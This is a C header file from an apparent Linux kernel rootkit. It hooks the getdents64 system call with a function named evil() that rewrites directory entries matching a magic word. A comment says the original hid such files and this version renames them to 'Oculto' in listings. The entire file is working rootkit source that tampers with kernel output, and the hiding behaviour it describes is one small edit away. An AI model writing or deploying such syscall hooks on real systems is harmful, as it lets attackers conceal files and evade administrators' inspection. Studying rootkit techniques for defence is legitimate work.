#pragma once 

#include "rootkit.h"
#include <linux/cred.h>
#include <linux/linkage.h>
#include <linux/stddef.h>
#include <linux/syscalls.h>
#include <linux/dirent.h>

extern char* MAGIC_WORD;

/*

 * evil() - VERSION MODIFICADA
 * Original: OCULTA archivos que contengan MAGIC_WORD
 * Modificado: los MUESTRA con el nombre "Oculto"
 * Se elimino vfs_fstatat (incompatible con kernel 7.0)
 */

asmlinkage long (*orig_sys_getdents64)(const struct pt_regs *);

static __always_inline int evil(struct linux_dirent64 __user *dirent, int res, int fd);

asmlinkage long hook_sys_getdents64(const struct pt_regs *regs)
{
    struct linux_dirent64 __user *dirent;
    long ret;
    unsigned int count;
    int fd;

    if (!orig_sys_getdents64)
        return -ENOSYS;

    fd = regs->di;
    dirent = (struct linux_dirent64 __user *)regs->si;
    count = regs->dx;

    ret = orig_sys_getdents64(regs);
    if (ret > 0 && dirent && count > 0)
        evil(dirent, ret, fd);

    return ret;
}

__always_inline int evil(struct linux_dirent64 __user *dirent, int res, int fd)
{
    int err;
    unsigned long off = 0;
    struct linux_dirent64 *kdir, *kdirent;

    (void)fd;

    kdirent = kzalloc(res, GFP_KERNEL);
    if (kdirent == NULL)
        return res;

    err = copy_from_user(kdirent, dirent, res);

    if (err)
        goto out;

    while (off < res) {
        kdir = (void *)kdirent + off;

        if (strstr(kdir->d_name, MAGIC_WORD)) {
            size_t name_len = strnlen(kdir->d_name, 255);
            size_t new_len = strlen("Oculto");

            pr_debug("Renombrando archivo a 'Oculto': %s\n", kdir->d_name);
            if (name_len >= new_len) {
                memcpy(kdir->d_name, "Oculto", new_len);
                kdir->d_name[new_len] = '\0';
            }
        }
        off += kdir->d_reclen;
    }
    err = copy_to_user(dirent, kdirent, res);

out:
    kfree(kdirent);
    return res;
}
